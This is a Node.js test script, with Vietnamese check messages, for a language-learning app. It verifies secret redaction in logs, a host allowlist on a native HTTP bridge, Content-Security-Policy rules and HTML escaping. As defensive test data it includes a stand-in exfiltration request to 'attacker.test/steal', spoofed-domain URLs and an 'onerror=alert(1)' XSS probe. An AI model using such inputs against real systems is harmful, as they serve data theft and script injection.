#!/usr/bin/env node
import fs from 'node:fs';
import path from 'node:path';
import vm from 'node:vm';
import { fileURLToPath } from 'node:url';
import { makeI18n } from './i18n_stub.mjs';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const APP = fs.readFileSync(path.join(ROOT, 'src', 'app.js'), 'utf8');
const { Lx } = makeI18n('vi');
let passed = 0, failed = 0;
function check(ok, msg) { if (ok) passed++; else failed++; console.log((ok ? '  ✓ ' : '  ✗ ') + msg); }

function block(src, startMarker) {
  const s = src.indexOf(startMarker);
  if (s < 0) throw new Error('không thấy: ' + startMarker);
  let i = src.indexOf('{', s), depth = 0, q = null;
  for (; i < src.length; i++) {
    const c = src[i];
    if (q) { if (c === '\\') { i++; continue; } if (c === q) q = null; continue; }
    if (c === '"' || c === "'" || c === '`') { q = c; continue; }
    if (c === '{') depth++;
    else if (c === '}') { depth--; if (!depth) return src.slice(s, i + 1); }
  }
  throw new Error('không khớp ngoặc: ' + startMarker);
}
function line(src, startMarker) { const s = src.indexOf(startMarker); const e = src.indexOf(';\n', s); return src.slice(s, e + 1); }

const redactSrc = APP.slice(APP.indexOf('const redactSecrets'), APP.indexOf("const Cap = window.Capacitor"));
const ctx1 = vm.createContext({});
vm.runInContext(redactSrc + '\nthis.redactSecrets = redactSecrets;', ctx1);
const R = ctx1.redactSecrets;
const KEY = 'AIzaSyA1b2C3d4E5f6G7h8I9j0KlMnOpQrStUv';
const wss = `wss://generativelanguage.googleapis.com/ws/google.ai.generativelanguage.v1beta.GenerativeService.BidiGenerateContent?key=${KEY}`;
check(!R(wss).includes(KEY) && R(wss).includes('?key=[API key]'), 'URL WebSocket Live có ?key= → che key');
check(!R('x-goog-api-key: ' + KEY).includes(KEY), 'key AIza… trong chuỗi bất kỳ → che');
check(!R('https://x.test/a?access_token=ya29.abcdef123456&b=1').includes('ya29.abcdef123456'), 'access_token trong URL → che');
check(R('Authorization: Bearer cf_abcdefghijklmnop').endsWith('Bearer [hidden]'), 'header Bearer (token Cloudflare) → che');
check(R('Gemini OK model=gemini-3.5-flash key=...6789') === 'Gemini OK model=gemini-3.5-flash key=...6789', 'log bình thường (key=...6789 của Python) giữ nguyên');
check(R(null) === '' && R(undefined) === '', 'null/undefined → chuỗi rỗng');
check(/const redact = redactSecrets;/.test(APP), 'báo cáo nội dung AI dùng chung hàm che key');

const onMsg = block(APP, 'onMessage(m) {');
const logs = [], notes = [];
const ctx2 = vm.createContext({ redactSecrets: R, console: { log: (...a) => logs.push(a.join(' ')), error: (...a) => logs.push(a.join(' ')) },
  Chat: { noteError: (t) => notes.push(t), fromBot() {} }, $: () => ({ style: {} }), UI: { status() {} }, Models: { set() {} }, Bridge: { handle() {} }, onReady() {}, bootError() {}, Lx });
vm.runInContext(`this.S = { waits: new Map(), ready: true, crashed() {}, ${onMsg} };`, ctx2);
ctx2.S.onMessage({ type: 'log', level: 'error', text: '2026-12-05 - ERROR - live connect failed ' + wss });
check(logs.length === 1 && !logs[0].includes(KEY) && logs[0].startsWith('[py]'), 'Server.onMessage: log [py] không lộ key');
check(notes.length === 1 && !notes[0].includes(KEY), 'lỗi ghi vào Chat.noteError (có thể vào báo cáo) không lộ key');

const features = JSON.parse(fs.readFileSync(path.join(ROOT, 'bot', 'product.json'), 'utf8')).features;
const nh = line(APP, 'const NATIVE_HTTP_HOSTS') + '\n' + block(APP, 'function nativeHttpAllowed(url)') + '\n' + block(APP, 'async function nativeHttp(r)');
const sent = [], warns = [];
const ctx3 = vm.createContext({ Lx, URL, enabled: (f) => features[f] === true, console: { warn: (...a) => warns.push(a.join(' ')) }, isNative: false, plugin: () => null, FormData: class { append() {} },
  fetch: async (url) => { sent.push(url); return { status: 200, text: async () => '{"ok":true}' }; } });
vm.runInContext(nh + '\nthis.nativeHttp = nativeHttp; this.allowed = nativeHttpAllowed;', ctx3);
const A = ctx3.allowed;
check(A('https://api.cloudflare.com/client/v4/accounts/x/ai/run/m') === features.ai_lessons && !A('https://docs.google.com/forms/d/e/x/formResponse') && !A('https://api.revenuecat.com/v1'), 'cầu nối HTTP chỉ mở máy chủ vẽ hình khi phần tạo bài đang bật');
check(!A('http://api.cloudflare.com/x') && !A('https://api.cloudflare.com.evil.test/x') && !A('https://evil.test/?h=api.cloudflare.com') && !A('notaurl') && !A(''),
  'chặn http thường, tên miền giả mạo, host lạ, URL hỏng');
const bad = await ctx3.nativeHttp({ url: 'https://attacker.test/steal', method: 'POST', json: { a: 1 } });
check(bad.error && /không được phép/.test(bad.error) && sent.length === 0 && warns.some((w) => w.includes('attacker.test')), 'host ngoài danh sách → trả lỗi, KHÔNG gửi, console.warn');
const RT = fs.readFileSync(path.join(ROOT, 'pyshims', 'app_runtime.py'), 'utf8');
const used = [];
for (const m of RT.matchAll(/request\('native_http'/g)) {
  const before = RT.slice(Math.max(0, m.index - 1200), m.index);
  const all = [...before.matchAll(/url\s*=\s*f?'(https?:\/\/[^/'{]+)/g)];
  if (all.length) used.push(new URL(all[all.length - 1][1]).hostname);
}
check(used.length >= 1 && (features.ai_lessons || used.every((h) => !ctx3.allowed('https://' + h + '/'))), `phần tạo ảnh tắt thì máy chủ của nó cũng bị chặn (${used.join(', ')})`);

function csp(html) { const m = html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)"/); return m ? Object.fromEntries(m[1].split(';').map((d) => d.trim().split(/\s+/)).filter((x) => x[0]).map((x) => [x[0], x.slice(1)])) : null; }
const idx = csp(fs.readFileSync(path.join(ROOT, 'src', 'index.html'), 'utf8'));
check(idx && idx['object-src'][0] === "'none'" && idx['default-src'][0] === "'self'" && idx['frame-src'].join(' ') === "'self'", 'index.html: CSP có default-src self, object-src none, frame-src chỉ self');
check(idx && !idx['script-src'].includes("'unsafe-inline'") && !idx['script-src'].includes("'unsafe-eval'"), "index.html: script-src không có 'unsafe-inline'/'unsafe-eval'");
check(idx && idx['connect-src'].filter((h) => /^(https|wss):/.test(h)).every((h) => h.endsWith('//generativelanguage.googleapis.com')), 'index.html: ngoài app chỉ được gọi Google Gemini');
const maker = csp(fs.readFileSync(path.join(ROOT, 'bot', 'webapp', 'crear.html'), 'utf8'));
check(maker && maker['connect-src'].join(' ') === "'self' https://generativelanguage.googleapis.com" && maker['script-src'].join(' ') === "'self'", 'crear.html: chỉ gọi app và Google Gemini, không có script inline');
for (const f of ['leccion.html', 'practica.html', 'grammar.html', 'sonidos.html']) {
  const c = csp(fs.readFileSync(path.join(ROOT, 'bot', 'webapp', f), 'utf8'));
  check(c && c['connect-src'].join(' ') === "'self'" && c['script-src'].join(' ') === "'self'", `${f}: học ngoại tuyến, không được gọi mạng ngoài, không có script inline`);
}
const indexHtml = fs.readFileSync(path.join(ROOT, 'src', 'index.html'), 'utf8');
check(!/<script(?![^>]*\bsrc=)[^>]*>/i.test(indexHtml) && !/\son[a-z]+="/i.test(indexHtml), 'index.html: không có script inline / thuộc tính onclick (CSP không cần unsafe-inline cho script)');
for (const f of ['api-key.html', 'vocab6000/index.html']) {
  const c = csp(fs.readFileSync(path.join(ROOT, 'bot', 'webapp', f), 'utf8'));
  check(c && c['object-src'][0] === "'none'" && c['connect-src'].includes("'self'") && c['connect-src'].includes('wss://generativelanguage.googleapis.com') && !c['script-src'],
    `WebApp ${f}: CSP giới hạn connect-src/object-src (không đụng script inline)`);
}

for (const f of ['profesor.html', 'interprete.html']) {
  const c = csp(fs.readFileSync(path.join(ROOT, 'bot', 'webapp', f), 'utf8'));
  check(c['script-src'].join(' ') === "'self'" && c['object-src'][0] === "'none'" && c['connect-src'].join(' ') === "'self' blob: data: https://generativelanguage.googleapis.com wss://generativelanguage.googleapis.com", f + ': chỉ gọi Gemini, không có script inline');
}
check(/z\.innerHTML = `<img src="\$\{esc\(src\)\}">`/.test(APP), 'zoom(): src ảnh được escape');
check(/\^data:image\\\/\[a-z\+\]\+;base64,/.test(APP), 'ảnh thử Cloudflare: chỉ nhận data:image/…;base64');
const apiKey = fs.readFileSync(path.join(ROOT, 'bot', 'webapp', 'api-key.html'), 'utf8');
const maskSrc = apiKey.match(/function mask\(k\)\{[^}]*\}/)[0];
const ctx5 = vm.createContext({}); vm.runInContext(maskSrc + '\nthis.mask = mask;', ctx5);
check(!/[<>"]/.test(ctx5.mask('<img src=x onerror=alert(1)>')) && ctx5.mask(KEY) === 'AIza…StUv', 'api-key: mask() escape HTML, vẫn hiện 4 ký tự đầu/cuối');

console.log(`\n${passed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);
